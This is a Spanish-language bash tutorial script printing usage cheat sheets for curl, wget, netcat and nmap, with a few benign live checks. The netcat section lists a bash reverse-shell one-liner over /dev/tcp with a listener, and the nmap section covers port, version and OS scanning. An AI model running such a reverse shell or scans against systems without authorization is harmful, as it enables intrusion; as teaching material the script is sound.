#!/usr/bin/env bash
# =============================================================================
# 03_herramientas_red.sh
# Herramientas de red avanzadas — curl, wget, netcat, nmap básico
# =============================================================================

# -----------------------------------------------------------------------------
# curl — transferencia de datos HTTP/S
# -----------------------------------------------------------------------------
echo "=== curl ==="
cat << 'EOF'
curl es la navaja suiza de las peticiones HTTP.

USO BÁSICO:
  curl url                          → GET básico
  curl -o archivo.html url          → guardar en archivo
  curl -O url/archivo.zip           → guardar con nombre original
  curl -L url                       → seguir redirecciones
  curl -s url                       → silencioso (sin progreso)
  curl -I url                       → solo headers (HEAD request)
  curl -v url                       → verbose (debug)

MÉTODOS HTTP:
  curl -X POST url                  → POST
  curl -X DELETE url                → DELETE
  curl -X PUT url                   → PUT

DATOS:
  curl -d "key=value" url           → POST con form data
  curl -H "Content-Type: application/json" \
       -d '{"key":"value"}' url     → POST JSON

HEADERS:
  curl -H "Authorization: Bearer token" url
  curl -H "User-Agent: MiApp/1.0" url
  curl -b "cookie=valor" url        → enviar cookie

UTILIDADES:
  curl -w "%{http_code}" -o /dev/null -s url  → solo el status code
  curl --max-time 5 url             → timeout de 5 segundos
  curl -k url                       → ignorar certificado SSL (inseguro)
EOF
echo ""

echo "--- Ejemplo: obtener IP pública ---"
curl -s --max-time 5 https://api.ipify.org 2>/dev/null && echo "" || echo "  (sin conectividad)"
echo ""

echo "--- Status code de un sitio ---"
code=$(curl -w "%{http_code}" -o /dev/null -s --max-time 5 https://google.com 2>/dev/null || echo "000")
echo "  google.com → HTTP $code"
echo ""

# -----------------------------------------------------------------------------
# wget — descarga de archivos
# -----------------------------------------------------------------------------
echo "=== wget ==="
cat << 'EOF'
wget está más orientado a descargas que a peticiones HTTP.

  wget url                          → descargar archivo
  wget -O nombre.zip url            → guardar con nombre específico
  wget -q url                       → silencioso
  wget -c url                       → continuar descarga interrumpida
  wget -r -l 2 url                  → descargar recursivo (2 niveles)
  wget --mirror url                 → mirror completo de un sitio
  wget --user=user --password=pass url  → con autenticación
EOF
echo ""

# -----------------------------------------------------------------------------
# netcat (nc) — conexiones TCP/UDP
# -----------------------------------------------------------------------------
echo "=== netcat (nc) ==="
cat << 'EOF'
netcat es el "cuchillo suizo" de las redes TCP/UDP.

ESCANEO DE PUERTOS:
  nc -zv host 80          → verificar si puerto 80 está abierto
  nc -zv host 20-25       → escanear rango de puertos

TRANSFERENCIA DE ARCHIVOS:
  # Receptor:
  nc -l -p 9999 > archivo_recibido.txt
  # Emisor:
  nc host 9999 < archivo.txt

CHAT SIMPLE:
  # Servidor:
  nc -l -p 1234
  # Cliente:
  nc localhost 1234

BANNER GRABBING (ver qué corre en un puerto):
  nc host 22              → ver banner de SSH
  nc host 80              → luego escribir: GET / HTTP/1.0

BASH REVERSE SHELL (solo en sistemas autorizados):
  nc -lvnp 4444                         → listener
  bash -i >& /dev/tcp/host/4444 0>&1   → conexión saliente
EOF
echo ""

echo "--- Verificar puerto con nc ---"
if command -v nc &>/dev/null; then
    nc -zv -w 2 8.8.8.8 53 2>&1 && echo "  Puerto 53 (DNS) de 8.8.8.8: ABIERTO" || echo "  Puerto 53: CERRADO o sin conectividad"
else
    echo "  (nc no instalado)"
fi
echo ""

# -----------------------------------------------------------------------------
# nmap — escaneo de red (básico)
# -----------------------------------------------------------------------------
echo "=== nmap (básico) ==="
cat << 'EOF'
nmap es el estándar para escaneo de redes y puertos.
SIEMPRE usar solo en sistemas propios o con autorización.

ESCANEOS BÁSICOS:
  nmap host                     → escaneo básico de puertos comunes
  nmap -p 80,443,22 host        → puertos específicos
  nmap -p 1-1000 host           → rango de puertos
  nmap -p- host                 → todos los puertos (65535)
  nmap 192.168.1.0/24           → escanear red completa

FLAGS ÚTILES:
  -sV   → detectar versiones de servicios
  -O    → detectar sistema operativo
  -sC   → scripts por defecto (NSE)
  -A    → agresivo (OS + versión + scripts + traceroute)
  -T4   → velocidad agresiva (0=lento, 5=insane)
  -Pn   → no hacer ping previo
  -sn   → solo descubrir hosts (sin escanear puertos)

OUTPUTS:
  nmap -oN salida.txt host      → guardar en texto
  nmap -oX salida.xml host      → guardar en XML
  nmap -oG salida.gnmap host    → formato grepable
EOF
echo ""

if command -v nmap &>/dev/null; then
    echo "--- nmap localhost (puertos comunes) ---"
    nmap -T4 localhost 2>/dev/null | head -15
else
    echo "  (nmap no instalado — sudo pacman -S nmap)"
fi
